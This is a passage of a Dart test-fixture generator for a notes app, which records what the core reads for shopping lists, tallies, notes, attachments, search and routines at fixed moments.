  return {'now': moment.toIso8601String(), 'rows': rows};
}

/// Today's Shopping List rows of [store] on UTC: each list, how it shows
/// and its open Lines.
List<Map<String, Object?>> _shoppingRows(Store store) => [
  for (final (:list, :shows, :lines) in ShoppingLists(
    store,
  ).agendaRows((utc) => utc))
    {
      'note': list.noteId,
      'shows': shows.code,
      'lines': [for (final l in lines) l.id],
    },
];

/// What [read] gives with the old Device setting of #123 set to [old], or
/// unset for null; unset again after.
T _withOldShoppingAgenda<T>(Store store, String? old, T Function() read) {
  const key = 'shoppingAgenda';
  if (old == null) {
    store.removeLocalSetting(key);
  } else {
    store.setLocalSetting(key, old);
  }
  final out = read();
  store.removeLocalSetting(key);
  return out;
}

/// A Shopping List as the fixtures list it.
Map<String, Object?> _shoppingList(ShoppingList list) => {
  'making': list.making,
  'lines': [
    for (final l in list.lines)
      {
        'id': l.id,
        'text': l.text,
        'reappear': l.reappear.code,
        'struck': l.struck,
        'checkedAt': l.checkedAt?.toIso8601String(),
        'backOn': l.backOn?.toString(),
        'backIn': l.backIn?.toString(),
        'cameBackOn': l.cameBackOn?.toString(),
        'order': l.order,
      },
  ],
  'count': list.count,
  'openCount': list.openCount,
  'struckCount': list.struckCount,
};

/// The moments the Shopping Lists are read at: around the starts of the
/// days Lines come back on the European wall clock.
final _shoppingMoments = [
  DateTime.utc(2026, 1, 7, 22, 59, 59),
  DateTime.utc(2026, 1, 7, 23),
  DateTime.utc(2026, 1, 8, 22, 59, 59),
  DateTime.utc(2026, 1, 8, 23),
  DateTime.utc(2026, 1, 14, 22, 59, 59),
  DateTime.utc(2026, 1, 14, 23),
  DateTime.utc(2026, 1, 21, 23),
  DateTime.utc(2026, 1, 28, 23),
  DateTime.utc(2026, 1, 31, 22, 59, 59),
  DateTime.utc(2026, 1, 31, 23),
  DateTime.utc(2026, 2, 2, 23),
  DateTime.utc(2026, 2, 27, 23),
  DateTime.utc(2026, 3, 13, 23),
  DateTime.utc(2027, 1, 30, 23),
];

/// The values of the Device setting before #186 the Shopping Lists'
/// Agenda rows are read with: none, each one, and one no app writes.
const _oldShoppingAgenda = [null, 'lines', 'back', 'open', 'off', 'sideways'];

/// Each Shopping List of [store] at each of [_shoppingMoments] on the
/// European wall clock, with the text each goes back to as a plain Note
/// and the lists on the Agenda by each value of the old Device setting,
/// how each list shows there and whether the choice applies to it,
/// which Notes may become one, the Routines with what is Done, and how
/// reappear times and names are read. Leaves the clock held as it was,
/// and the old Device setting unset.
Map<String, Object?> _shoppingLists(Store store) {
  final lists = ShoppingLists(store);
  final ids = store.entitiesOfType(NoteKeys.typeNote)..sort();
  final held = _held;
  final at = [
    for (final moment in _shoppingMoments)
      () {
        _held = moment;
        final shown = lists.ofNotes(ids, _frogDay(0));
        return {
          'now': moment.toIso8601String(),
          'lists': {
            for (final MapEntry(:key, :value) in shown.entries)
              key: _shoppingList(value),
          },
          'plain': {
            for (final MapEntry(:key, :value) in shown.entries)
              key: ShoppingLists.plainText(Notes(store).byId(key)!.text, value),
          },
          'agenda': {
            for (final old in _oldShoppingAgenda)
              old ?? 'none': [
                for (final (:list, :shows, :lines) in _withOldShoppingAgenda(
                  store,
                  old,
                  () => lists.agendaRows(_frogDay(0)),
                ))
                  {
                    'note': list.noteId,
                    'shows': shows.code,
                    'lines': [for (final l in lines) l.id],
                  },
              ],
          },
          // The Lines checked today after the open ones (#276).
          'checkedToday': [
            for (final (:list, :shows, :lines) in lists.agendaRows(
              _frogDay(0),
              checkedToday: true,
            ))
              {
                'note': list.noteId,
                'shows': shows.code,
                'lines': [for (final l in lines) l.id],
              },
          ],
        };
      }(),
  ];
  _held = held;
  return {
    'at': at,
    'isShoppingList': {for (final id in ids) id: lists.isShoppingList(id)},
    'mayMake': {for (final id in ids) id: lists.mayMake(id)},
    'onAgenda': {
      for (final old in _oldShoppingAgenda)
        old ?? 'none': _withOldShoppingAgenda(store, old, () {
          return {
            for (final id in ids)
              if (lists.isShoppingList(id)) id: lists.onAgenda(id).code,
          };
        }),
    },
    'mayShowOnAgenda': {for (final id in ids) id: lists.mayShowOnAgenda(id)},
    'routines': [
      for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
        if (Routines(store).byId(id) case final routine?) _routine(routine),
    ],
    'reappear': {
      for (final code in [
        'once',
        'none',
        '1w',
        '2w',
        '3w',
        '4w',
        '1d',
        '20w',
        '3m',
        '99y',
        '0',
        '5',
        'x',
        '',
        '0w',
        '01w',
        '100d',
        '1W',
        'w1',
        '1 w',
      ])
        code: Reappear.read(code).code,
    },
    'names': {
      for (final text in [
        ' Milk ',
        'ÄPFEL',
        'İstanbul',
        'STRAẞE',
        'ΟΔΟΣ',
        ' Tea　',
        '﻿Bom',
      ])
        text: ShoppingLists.nameKey(text),
    },
    // The voice captures that still owe a list the items said (#311).
    'owing': {for (final id in ids) id: ?lists.owedTo(id)},
    'spoken': {
      for (final text in [
        'Milch, Eier und Brot.',
        'milk, eggs, and bread',
        'Butter UND Käse And tea',
        'Hundefutter und Brandsalbe',
        'sand and candy',
        'Milch. Eier? Brot! Käse; Wurst… Senf\nTee\r\nZucker',
        '1,5 Liter Milch, 2.5 kg Mehl, 3, 4',
        '1.5.2026, 7,',
        '  Oat\tmilk ,, and , und\n\n',
        '\u3000Tee\u00a0und\ufeffKaffee\u2028Reis',
        ' . , und ',
        '',
        'Milch und Milch',
        'und',
        'Und so weiter',
      ])
        text: ShoppingLists.spokenItems(text),
    },
  };
}

Map<String, Object?> _tallies(Store store) {
  final tallies = Tallies(store);
  String? number(double? value) => value == null || tallyMicro(value) == null
      ? null
      : encodeTallyNumber(value);
  final noteIds = [
    for (final id in store.entitiesOfType(NoteKeys.typeNote)..sort())
      if (tallies.isTally(id)) id,
  ];
  Map<String, Object?> entry(Tally tally, TallyEntry e) => {
    'id': e.id,
    'noteId': e.noteId,
    'at': e.at.toIso8601String(),
    'values': {
      for (final id in e.values.keys.toList()..sort()) id: number(e.values[id]),
    },
    'counted': {
      for (final f in tally.fields) f.id: ?tally.countedMicro(e, f.id),
    },
    'sets': [
      for (final set in tally.setsOf(e))
        {for (final id in set.keys.toList()..sort()) id: number(set[id])},
    ],
    'line': e.line,
    'trashed': e.trashed?.toIso8601String(),
    'author': store.authorOf(e.id)?.id,
  };
  return {
    'tallies': {
      for (final id in noteIds)
        if (tallies.byNote(id) case final tally?)
          id: [
            for (final f in tally.fields)
              {
                'id': f.id,
                'noteId': f.noteId,
                'name': f.name,
                'unit': f.unit,
                'kind': f.kind.name,
                'target': number(f.target),
                'rule': f.rule.name,
                'hidden': f.hidden,
                'check': f.check,
                'multiplies': f.multiplies,
                'hasEntries': f.hasEntries,
                'added': f.added.toIso8601String(),
              },
          ],
    },
    'settings': {
      for (final id in noteIds)
        if (tallies.byNote(id) case final tally?)
          id: {
            'bar': tally.bar.name,
            'countsInSets': tally.countsInSets,
            'sets': tally.sets,
          },
    },
    'all': [for (final tally in tallies.all()) tally.noteId],
    'entries': {
      for (final id in noteIds)
        id: [
          for (final e in tallies.entries(id)) entry(tallies.byNote(id)!, e),
        ],
    },
    'mine': {
      for (final id in noteIds)
        id: [
          for (final e in tallies.entries(
            id,
            filter: const PersonFilter(me: true),
          ))
            e.id,
        ],
    },
    'removed': {
      for (final id in noteIds)
        id: [
          for (final e in tallies.removedEntries(id))
            entry(tallies.byNote(id)!, e),
        ],
    },
    'charts': {
      for (final tally in tallies.all())
        tally.noteId: {
          for (final field in tally.fields)
            field.id: {
              for (final period in TallyPeriod.values)
                period.name: [
                  for (final bar in tallies.chart(
                    tally.noteId,
                    field.id,
                    _europe,
                    period: period,
                  ))
                    {
                      'start': '${bar.start}',
                      'end': '${bar.end}',
                      'value': number(bar.value),
                      'entries': bar.entries,
                    },
                ],
            },
        },
    },
    'checkMoments': [for (final now in _checkMoments) now.toIso8601String()],
    'checks': {
      for (final tally in tallies.all())
        if (tally.fields.any((f) => f.check))
          tally.noteId: {
            for (final field in tally.fields)
              if (field.check)
                field.id: [
                  for (final now in _checkMoments)
                    _checks(
                      tally,
                      field.id,
                      tallies.entries(tally.noteId),
                      now,
                    ),
                ],
          },
    },
    'units': _units(),
  };
}

/// The moments the Check fields of Tallies are read at (obf-1203), on the
/// European wall clock: the last second of 2025 there and its New Year's
/// Day, a Saturday, Sunday and Monday of a week begun in 2025, a Sunday
/// in February and one in March.
final _checkMoments = [
  DateTime.utc(2025, 12, 31, 22, 59, 59),
  DateTime.utc(2025, 12, 31, 23),
  DateTime.utc(2026, 1, 3, 12),
  DateTime.utc(2026, 1, 4, 12),
  DateTime.utc(2026, 1, 5, 12),
  DateTime.utc(2026, 2, 1, 12),
  DateTime.utc(2026, 3, 1, 12),
];

/// The days weeks start on the Check fields are counted with (obf-1203).
const _checkWeekStarts = [DateTime.monday, DateTime.saturday, DateTime.sunday];

/// When the Check field [id] of [tally] was last ticked among [entries]
/// and how often this week, month and year, at [now] on the European wall
/// clock, weeks from each of [_checkWeekStarts] (obf-1203).
Map<String, Object?> _checks(
  Tally tally,
  String id,
  List<TallyEntry> entries,
  DateTime now,
) {
  final last = tally.lastCheck(id, entries, now, _europe);
  return {
    'now': now.toIso8601String(),
    'last': last == null ? null : '${last.day}',
    'daysAgo': last?.daysAgo,
    'counts': {
      for (final weekStart in _checkWeekStarts)
        '$weekStart': switch (tally.checkCounts(
          id,
          entries,
          now,
          _europe,
          weekStart: weekStart,
        )) {
          (:final week, :final month, :final year) => {
            'week': week,
            'month': month,
            'year': year,
          },
        },
    },
  };
}

/// The units of Tallies on both systems: each known unit and a typed
/// one with numbers converted both ways and shown, numbers read as typed,
/// numbers kept and read back, and the system of a few regions.
Map<String, Object?> _units() {
  String? number(double value) =>
      tallyMicro(value) == null ? null : encodeTallyNumber(value);
  const values = [-40.0, 0.0, 1.0, 2.5, 135.0, 1234.5678, 3725.4];
  const typed = [
    '1:30',
    '1,5',
    '-4',
    '12',
    '0.25',
    '1:75',
    '2:00:00',
    '-0:30',
    'abc',
    '1e3',
    '',
    '1.',
    '1000000001',
  ];
  return {
    'units': [
      for (final unit in [...TallyUnits.known.map((k) => k.code), 'pages'])
        for (final system in UnitSystem.values)
          {
            'unit': unit,
            'system': system.name,
            'kind': TallyUnits.kindOf(unit).name,
            'rule': TallyUnits.defaultRule(TallyUnits.kindOf(unit)).name,
            'shownUnit': TallyUnits.shownUnit(unit, system),
            'toBase': [
              for (final v in values)
                number(TallyUnits.toBase(v, unit, system)),
            ],
            'fromBase': [
              for (final v in values)
                number(TallyUnits.fromBase(v, unit, system)),
            ],
            'shown': [
              for (final v in values)
                TallyUnits.formatShown(v, unit, system, decimal: ','),
            ],
            'read': [
              for (final text in typed)
                switch (TallyUnits.parseShown(text, unit, system)) {
                  final base? => number(base),
                  null => null,
                },
            ],
          },
    ],
    'kept': [
      for (final v in [
        20.0,
        -3.5,
        0.1 + 0.2,
        5 * 1609.344,
        0.0000004,
        0.0000006,
        -0.0000006,
        1e9,
        1e9 + 1,
        double.nan,
      ])
        number(v),
    ],
    'readBack': [
      for (final text in [
        '8046.72',
        '-3.5',
        '0',
        '-0',
        '1.',
        '01',
        '1.50',
        '1e3',
        ' 1',
        '1.0000001',
        '1000000000.000001',
        '1000000000',
        '',
      ])
        decodeTallyMicro(text),
    ],
    'regions': {
      for (final region in ['US', 'us', 'LR', 'MM', 'GB', 'DE', ''])
        region: TallyUnits.systemForRegion(region).name,
    },
  };
}

/// A small JPEG, different for every [n], with an APP0, an Exif APP1,
/// an ICC APP2 and a comment before its tables and scan: stripping keeps
/// APP0, the tables and the scan.
Uint8List _photo(int n) {
  List<int> segment(int marker, List<int> body) => [
    0xFF,
    marker,
    (body.length + 2) >> 8,
    (body.length + 2) & 0xFF,
    ...body,
  ];
  return Uint8List.fromList([
    0xFF, 0xD8, //
    ...segment(0xE0, utf8.encode('JFIF\u0000')),
    ...segment(0xE1, utf8.encode('Exif\u0000\u0000GPS 52.5N 13.4E')),
    ...segment(0xE2, utf8.encode('ICC_PROFILE')),
    ...segment(0xFE, utf8.encode('taken by the fixture')),
    ...segment(0xDB, [0, n, n, n]),
    0xFF, 0xDA, 0x00, 0x03, n, //
    1, 2, 3, n,
    0xFF, 0xD9,
  ]);
}

/// The bytes of a voice recording, different for every [n]; the store
/// keeps them as they are, whatever they hold.
Uint8List _recording(int n) =>
    Uint8List.fromList([...utf8.encode('RIFF voice $n WAVE'), 0, n, 255]);

/// The queries every scenario's search is checked with.
const _queries = [
  '',
  'sauce',
  'MILK',
  'receipt',
  'dentist',
  'x-ray',
  'müller',
  // Folded (obf-1047): without the umlaut, in upper case.
  'MULLER',
  'called',
  'loop',
  ' e ',
  'heading',
  'format',
  // Marks only a text in a format not known here holds as written, and
  // words a formatted text reads as, never as written.
  '**',
  'milk #code',
  // A removed Photo Text, found nowhere.
  '4711',
];

/// Capture Contexts for the `sections` scenario: on the Dentist Notes,
/// their Amends and the Note merged in ([dentist]: the Note, its Amend,
/// the Note merged into it, the target, the target's Amend), and on the
/// loop and the stranger Note ([others]). Home holds the Kitchen, a
/// Named Place without a readable radius is skipped and a deleted one
/// no longer counts. Garbled values read as nothing.
void _captureContexts(Store store, List<String> dentist, List<String> others) {
  final notes = Notes(store);
  final places = NamedPlaces(store);
  final [a, moved, b, c, called] = dentist;
  final [x, y, z] = others;
  places.add('Home', Coordinates(52.52, 13.405), radius: 300);
  places.add('Kitchen', Coordinates(52.521, 13.405), radius: 30);
  final gone = places.add('Garden', Coordinates(52.5, 13.4), radius: 50);
  places.delete(gone.id);
  store.append('namedplace:wide', NamedPlaceKeys.type, 'namedPlace');
  store.append('namedplace:wide', NamedPlaceKeys.name, 'Everywhere');
  store.append('namedplace:wide', NamedPlaceKeys.centre, '52.52,13.405');
  store.append('namedplace:wide', NamedPlaceKeys.radius, 'wide');
  // In the Kitchen, inside Home: the smaller one.
  notes.locate(a, Coordinates(52.521, 13.405));
  notes.attachContext(
    a,
    calendarEvents: ['Standup', 'Lunch'],
    bluetoothDevices: ['Car kit'],
  );
  // About a kilometre north of Home: in no Named Place.
  notes.locate(moved, Coordinates(52.53, 13.405));
  notes.attachContext(moved, bluetoothDevices: ['Ear buds']);
  // At Home, written with spaces around the numbers.
  store.append(b, NoteKeys.location, ' 52.52 , 13.405 ');
  store.append(b, NoteKeys.sourcePackage, 'com.whatsapp');
  store.append(b, NoteKeys.sourceLabel, 'WhatsApp');
  store.append(b, NoteKeys.calendar, '["Dentist",3,null,"","Dentist"]');
  store.append(c, NoteKeys.location, 'somewhere');
  store.append(c, NoteKeys.calendar, 'not json');
  store.append(c, NoteKeys.bluetooth, '{"name":"Car kit"}');
  store.append(c, NoteKeys.sourcePackage, '');
  store.append(c, NoteKeys.sourceLabel, 'Ghost');
  store.append(called, SectionKeys.location, '91,0');
  store.append(called, NoteKeys.sourceLabel, 'Label alone');
  store.append(called, SectionKeys.bluetooth, '"Car kit"');
  store.append(x, NoteKeys.location, '52.52,13.405,0');
  store.append(x, NoteKeys.sourcePackage, 'org.example.notes');
  store.append(x, NoteKeys.calendar, '[]');
  // The Kitchen's centre, with a sign.
  store.append(y, NoteKeys.location, '+52.521,13.405e0');
  store.append(y, NoteKeys.calendar, '["Late"]');
  store.append(y, NoteKeys.calendar, null);
  // Where the deleted Garden was: in none.
  notes.locate(z, Coordinates(52.5, 13.4));
  store.append(z, NoteKeys.sourcePackage, 'com.example.mail');
  store.append(z, NoteKeys.sourceLabel, '  ');
}

/// A text in a format this version does not know, as a later version
/// would store it.
const _future =
    '{"format":"x-future","text":"# Heading\\n**bold** \\u00fc","x":1}';

/// Texts by the version of their structure, `v`: 1 written out though it
/// is the default, 1 in a format not known, 2 in a known format with a
/// key more, 2 without text, and one that is not a whole number. Every
/// other text says none, version 1.
const _versioned = [
  '{"format":"plain","text":"Version one written out","v":1}',
  '{"format":"x-future","text":"# Version one","v":1}',
  '{"format":"plain","text":"Version two","v":2,"x":1}',
  '{"format":"plain","v":2}',
  '{"format":"plain","text":"Odd version","v":"1"}',
];

/// A value that tests how the signed bytes escape text.
const _awkward =
    'Quote " backslash \\ slash / newline \n tab \t bell \u0001 '
    'umlaut ü emoji 🧠';

Map<String, Object?> _note(Note note) => {
  'id': note.id,
  'text': note.text,
  'textFormat': note.textFormat,
  'textVersion': note.textVersion,
  'textEditable': note.textEditable,
  'captured': note.captured.toUtc().toIso8601String(),
  'context': _context(note.context),
  'place': note.place,
  'importance': note.importance.name,
  'trashed': note.trashed?.toUtc().toIso8601String(),
  'mergedInto': note.mergedInto,
  'spawned': note.spawned,
  'photos': note.photos,
  'recordings': note.recordings,
  'transcripts': note.transcripts,
  'photoTexts': note.photoTexts,
  'removedPhotos': note.removedPhotos,
  'removedRecordings': note.removedRecordings,
  'removedTranscripts': note.removedTranscripts,
  'removedPhotoTexts': note.removedPhotoTexts,
  // Only while it shows no words, where it means something (obf-1395).
  if (note.shownName.isEmpty) 'wordless': note.wordless.name,
  ..._files(
    note.attachments,
    note.attachmentTexts,
    note.removedAttachments,
    note.removedAttachmentTexts,
  ),
  if (note.attachments.isNotEmpty) 'aloneFile': note.aloneFile?.hash,
  if (note.shownName.isEmpty && note.wordless == Wordless.file)
    'wordlessName': note.wordlessName,
};

/// The attached files of a Note or Section, only when it has any, so a
/// log without them reads as before (ADR 0047).
Map<String, Object?> _files(
  List<Attachment> files,
  Map<String, String> texts,
  List<Attachment> removed,
  List<String> removedTexts,
) => {
  if (files.isNotEmpty ||
      texts.isNotEmpty ||
      removed.isNotEmpty ||
      removedTexts.isNotEmpty) ...{
    'attachments': [for (final a in files) _attachment(a)],
    'attachmentTexts': texts,
    'removedAttachments': [for (final a in removed) _attachment(a)],
    'removedAttachmentTexts': removedTexts,
  },
};

Map<String, Object?> _attachment(Attachment a) => {
  'hash': a.hash,
  'name': a.name,
  'type': a.mediaType,
  'size': a.size,
  'pages': a.pages,
  'computer': a.computer,
  'kind': a.kind.name,
};

/// [context] beyond its capture time, which [_note] and [_section]
/// write as `captured`: coordinates as numbers, never formatted.
Map<String, Object?> _context(CaptureContext context) => {
  'location': switch (context.location) {
    final at? => [at.latitude, at.longitude],
    null => null,
  },
  'namedPlace': switch (context.namedPlace) {
    final place? => {
      'id': place.id,
      'name': place.name,
      'centre': [place.centre.latitude, place.centre.longitude],
      'radius': place.radius,
    },
    null => null,
  },
  'sourceApp': switch (context.sourceApp) {
    final app? => {
      'package': app.package,
      'label': app.label,
      'name': app.name,
    },
    null => null,
  },
  'calendarEvents': context.calendarEvents,
  'bluetoothDevices': context.bluetoothDevices,
  'hasMore': context.hasMore,
};

Map<String, Object?> _section(Section section) => {
  'id': section.id,
  'noteId': section.noteId,
  'text': section.text,
  'textFormat': section.textFormat,
  'textVersion': section.textVersion,
  'textEditable': section.textEditable,
  'captured': section.context.captured.toUtc().toIso8601String(),
  'context': _context(section.context),
  'photos': section.photos,
  'recordings': section.recordings,
  'transcripts': section.transcripts,
  'photoTexts': section.photoTexts,
  'removedPhotos': section.removedPhotos,
  'removedRecordings': section.removedRecordings,
  'removedTranscripts': section.removedTranscripts,
  'removedPhotoTexts': section.removedPhotoTexts,
  ..._files(
    section.attachments,
    section.attachmentTexts,
    section.removedAttachments,
    section.removedAttachmentTexts,
  ),
  'modified': section.modified?.toUtc().toIso8601String(),
  'editedBy': switch (section.editedBy) {
    final by? => {'id': by.id, 'name': by.name},
    null => null,
  },
};

/// The photos, recordings and files of [note] this Device may remove, as
/// `photo/<hash>`, `audio/<hash>` and `file/<hash>`.
List<String> _removable(Notes notes, Note note) => [
  for (final hash in note.photos)
    if (notes.mayRemovePhoto(note.id, hash)) 'photo/$hash',
  for (final hash in note.recordings)
    if (notes.mayRemoveRecording(note.id, hash)) 'audio/$hash',
  for (final a in note.attachments)
    if (notes.mayRemoveAttachment(note.id, a.hash)) 'file/${a.hash}',
];

List<Map<String, String>> _blobs(List<({String noteId, String hash})> list) => [
  for (final b in list) {'noteId': b.noteId, 'hash': b.hash},
];

/// What the core reads from [store]: the desktop core must read the same.
Map<String, Object?> _expected(Store store) {
  final notes = Notes(store);
  final places = Places(store);
  final noteIds = store.entitiesOfType(NoteKeys.typeNote)..sort();
  final all = notes.all();
  final trashed = notes.trashed();
  final placeIds = [
    for (final area in places.areas()) ...[
      area.id,
      for (final topic in places.topics(area.id)) topic.id,
    ],
  ];
  return {
    'now': store.clock().toIso8601String(),
    'device': store.deviceId,
    'areas': [
      for (final area in places.areas())
        {
          'id': area.id,
          'name': area.name,
          'starter': area.starter,
          'colour': area.colour,
          'icon': area.icon,
          'topics': [
            for (final topic in places.topics(area.id))
              {
                'id': topic.id,
                'areaId': topic.areaId,
                'name': topic.name,
                'starter': topic.starter,
                // Only where one is set (obf-1156), so the scenarios
                // before it read as they did.
                'icon': ?topic.icon,
              },
          ],
        },
    ],
    'notes': [
      for (final id in noteIds)
        if (notes.byId(id) case final note?) _note(note),
    ],
    'all': [for (final note in all) note.id],
    'unsorted': [for (final note in notes.unsorted()) note.id],
    'trashed': [for (final note in trashed) note.id],
    'inside': {
      for (final id in placeIds) id: [for (final n in notes.inside(id)) n.id],
    },
    'sections': {
      for (final note in [...all, ...trashed])
        note.id: [for (final s in notes.sections(note.id)) _section(s)],
    },
    'untranscribed': _blobs(notes.untranscribed()),
    'unreadPhotos': _blobs(notes.unreadPhotos()),
    'removable': {
      for (final id in noteIds)
        if (notes.byId(id) case final note?)
          if (_removable(notes, note) case final refs when refs.isNotEmpty)
            id: refs,
    },
    'shares': {
      for (final note in [...all, ...trashed])
        note.id: _share(
          NoteShare.of(
            note,
            notes.sections(note.id),
            date: (d) => d.toUtc().toIso8601String(),
          ),
        ),
    },
    'search': {
      for (final query in _queries)
        query: [for (final n in Search(store).notes(query)) n.id],
    },
    'searchWithin': {
      for (final id in placeIds)
        id: [for (final n in Search(store).notes('e', within: id)) n.id],
    },
    'findings': {
      for (final query in _findingQueries)
        query: {
          for (final n in Search(store).notes(query))
            n.id: _findingsOf(n, notes.sections(n.id), query),
        },
    },
    'conflicts': _conflicts(store.conflicts()),
  };
}

/// The queries whose places in each Note found are read (obf-1047).
const _findingQueries = [
  'MULLER',
  'dentist',
  'receipt',
  'called',
  'loop',
  'lease',
  'rent due',
];

/// The places of [query] in [note] and its [sections] (obf-1047), each
/// with the text it lies in, offsets counted in code points.
List<Map<String, Object?>> _findingsOf(
  Note note,
  List<Section> sections,
  String query,
) {
  int points(String text, int at) => text.substring(0, at).runes.length;
  return [
    for (final f in Findings.ofNote(note, query, sections: sections))
      if (_findingText(note, sections, f) case final text)
        {
          'cell': switch (f.cell) {
            null => null,
            final cell => {
              'column': cell.column,
              'row': cell.row,
              'table': cell.table,
              'tableStart': points(text, cell.tableStart),
            },
          },
          'context': f.context,
          'contextEnd': points(f.context, f.contextEnd),
          'contextStart': points(f.context, f.contextStart),
          'end': points(text, f.end),
          'key': f.key,
          'line': f.line,
          'part': f.part.name,
          'section': f.section,
          'start': points(text, f.start),
        },
  ];
}

/// The text [finding] lies in.
String _findingText(Note note, List<Section> sections, Finding finding) {
  final section = sections.where((s) => s.id == finding.section).firstOrNull;
  final key = finding.key;
  return switch (finding.part) {
    FindingPart.text => section?.shownText ?? note.shownText,
    FindingPart.transcript =>
      (section?.transcripts ?? note.transcripts)[key] ?? '',
    FindingPart.photoText =>
      (section?.photoTexts ?? note.photoTexts)[key] ?? '',
    FindingPart.attachmentText =>
      (section?.attachmentTexts ?? note.attachmentTexts)[key] ?? '',
    FindingPart.fileName =>
      (section?.attachments ?? note.attachments)
              .where((a) => a.hash == key)
              .firstOrNull
              ?.name ??
          '',
  };
}

/// What the `attachments` scenario reads beyond [_expected]: the files
/// waiting to be read on a phone and on a computer, the PDFs waiting for
/// their pages to be counted, what each Note may remove, searches for file
/// names and Attachment Texts, and the tree of [pack] with its keys, kinds
/// and sizes.
Map<String, Object?> _attachmentsOf(Store store, Pack pack) {
  final notes = Notes(store);
  return {
    'unreadPhone': _blobs(notes.unreadAttachments(computer: false)),
    'unreadComputer': _blobs(notes.unreadAttachments(computer: true)),
    'uncountedPdfs': _blobs(notes.uncountedPdfs()),
    'search': {
      for (final query in const [
        'rent due',
        'LEASE.PDF',
        'grüße',
        'GRUSSE',
        'keys: 2',
        'boxes.csv',
        'plan.ods',
        'power bill',
        'costs',
        'invfdp',
        'old.txt',
      ])
        query: [for (final n in Search(store).notes(query)) n.id],
    },
    'missing': store.missingBlobs(),
    'tree': _packItems(pack.tree()),
    'all': pack.allKeys().toList()..sort(),
    'start': pack.exportTicks().toList()..sort(),
    'size': pack.size(pack.allKeys()),
  };
}

/// [items] of a Pack's tree with their keys, kinds and sizes.
List<Map<String, Object?>> _packItems(List<PackItem> items) => [
  for (final i in items)
    {
      'key': i.key,
      'kind': i.kind.name,
      'size': i.size,
      'children': _packItems(i.children),
    },
];

/// What a Note hands to another app (#129), as the fixtures hold it; its
/// attached files (obf-1402) only when it has any, as [_files].
Map<String, Object?> _share(NoteShare share) => {
  'html': share.html,
  'photos': share.photos,
  'recordings': share.recordings,
  'text': share.text,
  if (share.attachments.isNotEmpty)
    'attachments': [for (final a in share.attachments) _attachment(a)],
};

/// [conflicts] as the fixtures hold them: the raw values of every
/// version, never formatted.
List<Map<String, Object?>> _conflicts(List<Conflict> conflicts) => [
  for (final c in conflicts)
    {
      'entity': c.entity,
      'unit': c.unit,
      'type': c.type,
      'resolvable': c.resolvable,
      'versions': [
        for (final v in c.versions)
          {
            'entry': v.entry.id,
            'device': v.entry.device,
            'recorded': v.entry.recorded.toUtc().toIso8601String(),
            'values': v.values,
          },
      ],
    },
];

/// Writes the photos, voice recordings, files and sounds of one's own
/// [store] holds as it keeps them, one file per blob named by its hash,
/// under [out].
void _writeBlobs(Store store, Directory out) {
  for (final id in store.entitiesOfType(NoteKeys.typeNote)) {
    final note = Notes(store).byId(id);
    if (note == null) continue;
    for (final (dir, hashes, bytes) in [
      ('photos', note.photos, store.photo),
      ('audio', note.recordings, store.audio),
      ('files', [for (final a in note.attachments) a.hash], store.file),
    ]) {
      for (final hash in hashes) {
        final held = bytes(hash);
        if (held == null) continue;
        final file = File('${out.path}/$dir/$hash');
        file.parent.createSync(recursive: true);
        file.writeAsBytesSync(held);
      }
    }
  }
  // A Routine's sound of one's own (obf-1258).
  for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)) {
    final hash = Routines(store).byId(id)?.ownSound?.hash;
    final held = hash == null ? null : store.sound(hash);
    if (hash == null || held == null) continue;
    final file = File('${out.path}/sounds/$hash');
    file.parent.createSync(recursive: true);
    file.writeAsBytesSync(held);
  }
}

Map<String, Object?> _routine(Routine routine) => {
  'id': routine.id,
  'noteId': routine.noteId,
  'start': '${routine.schedule.start}',
  'times': [for (final t in routine.schedule.times) '$t'],
  'rule': routine.schedule.rule?.format(),
  'done': {
    for (final key in routine.done.keys.toList()..sort())
      key: routine.done[key]?.toUtc().toIso8601String(),
  },
  'renag': routine.renag?.inMinutes,
  'escalation': routine.escalation,
  'scheduledAt': routine.scheduledAt?.toUtc().toIso8601String(),
  'trashed': routine.trashed?.toUtc().toIso8601String(),
  'trashedWith': routine.trashedWith,
  'reminder': routine.isReminder,
};

/// What the Routines of the `not-today` scenario come to: each with what
/// is skipped and moved, and at held moments the Agenda, the alarm plan,
/// the Missed Summary, what each Note asks to check off, what the
/// notifications may close and each Routine's history, on [_europe].
/// Leaves the clock held as it was.
Map<String, Object?> _notToday(Store store) {
  final routines = Routines(store);
  final ids = store.entitiesOfType(RoutineKeys.typeRoutine)..sort();
  String? iso(DateTime? at) => at?.toUtc().toIso8601String();
  Map<String, Object?> adherence(Adherence a) => {
    'done': a.done,
    'missed': a.missed,
    'skipped': a.skipped,
    'share': a.share,
  };
  List<Object?> rows(List<AgendaRow> rows) => [
    for (final row in rows)
      [
        row.routine.id,
        row.occurrence.key,
        iso(row.done),
        iso(row.skipped),
        row.moved,
      ],
  ];
  final held = _held;
  final checks = [
    // Saturday 08:30: the bins moved twice ring, Stretch is skipped.
    DateTime.utc(2026, 1, 3, 7, 30),
    // Monday noon: what Sunday Missed, never a skip.
    DateTime.utc(2026, 1, 5, 11),
    // A week on, the bins moved to Sunday Missed at last.
    DateTime.utc(2026, 1, 10, 11),
  ];
  final result = {
    'routines': [
      for (final id in ids)
        if (routines.byId(id) case final r?)
          {
            'id': r.id,
            'skipped': {
              for (final key in r.skipped.keys.toList()..sort())
                key: iso(r.skipped[key]),
            },
            'tomorrow': r.tomorrow.toList()..sort(),
            'moved': [for (final o in r.moved) o.key],
            'between': [
              for (final o in r.between(Day(2026, 1, 1), Day(2026, 1, 10)))
                o.key,
            ],
            'firstFrom': r.firstFrom(Day(2026, 1, 4))?.key,
          },
    ],
    'checks': [
      for (final now in checks)
        () {
          _held = now;
          final alarms = Alarms(store);
          final agenda = routines.agenda(_europe);
          final plan = alarms.plan(_europe);
          final missed = alarms.missed(_europe);
          return {
            'now': now.toIso8601String(),
            'agenda': {
              'today': rows(agenda.todayRows),
              'tomorrow': rows(agenda.tomorrowRows),
            },
            'alarms': [
              for (final a in plan)
                [a.id, iso(a.at), iso(a.endsAt), a.firesAfter(now) != null],
            ],
            'missed': {
              'count': missed.count,
              'nextChange': iso(missed.nextChange),
              'routines': [
                for (final m in missed.routines)
                  [
                    m.routine.id,
                    for (final o in m.missed)
                      [o.occurrence.key, iso(o.missedAt)],
                  ],
              ],
            },
            'openOf': {
              for (final note in Notes(store).all())
                note.id: [
                  for (final o in alarms.openOf(note.id, _europe))
                    [o.routine.id, o.occurrence.key, o.missed],
                ],
            },
            'recentlyDone': [
              for (final (id, o) in alarms.recentlyDone(_europe)) [id, o.key],
            ],
            'todayByNote': {
              for (final MapEntry(:key, :value)
